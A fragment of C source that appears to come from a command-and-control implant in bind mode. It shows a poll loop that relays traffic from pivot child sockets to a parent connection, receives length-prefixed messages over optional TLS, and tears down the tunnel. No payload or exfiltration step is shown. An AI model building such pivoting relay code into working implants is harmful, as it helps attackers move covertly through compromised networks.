            int has_pending = (a->download_head != NULL);
            int has_async   = 0;
            { char _jbuf[16]; has_async = (nax_async_list(_jbuf, sizeof(_jbuf)) > 0); }
            int timeout_ms  = (has_pending || has_async) ? 200 : -1;

            /* Build pollfd array: slot 0 = parent, slots 1..N = pivot children */
            int n_pivots = 0;
            { NaxPivot *p = a->pivot_head; while (p) { n_pivots++; p = p->next; } }

            struct pollfd *pfds = (struct pollfd *)malloc((1 + n_pivots) * sizeof(struct pollfd));
            if (!pfds) break;
            pfds[0].fd = cli; pfds[0].events = POLLIN; pfds[0].revents = 0;
            {
                int idx = 1; NaxPivot *p = a->pivot_head;
                while (p && idx <= n_pivots) {
                    pfds[idx].fd = p->sock; pfds[idx].events = POLLIN; pfds[idx].revents = 0;
                    idx++; p = p->next;
                }
            }

            int pr = poll(pfds, 1 + n_pivots, timeout_ms);

            if (pr < 0) { free(pfds); DBG("poll error"); break; }

            if (pr == 0) {
                /* Timeout — only when has_pending; loop to flush */
                free(pfds);
                continue;
            }

            /* Check pivot children first — relay their data to parent */
            if (n_pivots > 0) {
                process_pivots_bind(a, cli);
            }

            if (pfds[0].revents & (POLLHUP | POLLERR)) {
                free(pfds);
                DBG("parent disconnected (POLLHUP/POLLERR)");
                break;
            }

            if (pfds[0].revents & POLLIN) {
                free(pfds);
                uint8_t *raw     = NULL;
                uint32_t raw_len = 0;
                int recv_rc = g_cli_ssl ? tls_lp_recv(g_cli_ssl, &raw, &raw_len)
                                        : lp_recv(cli, &raw, &raw_len);
                if (recv_rc < 0) { DBG("lp_recv failed"); break; }
                DBG("received %u bytes from parent", raw_len);
                int rc = handle_parent_data(a, cli, raw, raw_len);
                free(raw);
                if (rc < 0) break;
            } else {
                free(pfds);
            }
        }

        /* Tear down: prevent new I/O, wait for in-flight ops, then free TLS.
         * 1. Set g_tunnel_sock = -1 → ssl_ref_acquire() returns NULL
         * 2. Wait until g_ssl_refcnt == 0 → all in-flight ops done
         * 3. Free SSL — guaranteed no thread is using it */
        pthread_mutex_lock(&g_sock_mutex);
        g_tunnel_sock = -1;
        while (g_ssl_refcnt > 0)
            pthread_cond_wait(&g_ssl_cond, &g_sock_mutex);
        pthread_mutex_unlock(&g_sock_mutex);
        if (g_cli_ssl) { SSL_shutdown(g_cli_ssl); SSL_free(g_cli_ssl); g_cli_ssl = NULL; }
        close(cli);
        DBG("parent session closed, waiting for next connection");
        gen_session_id(a->session_id);
    }

    close(srv);
    if (g_bind_ssl_ctx) { SSL_CTX_free(g_bind_ssl_ctx); g_bind_ssl_ctx = NULL; }
}
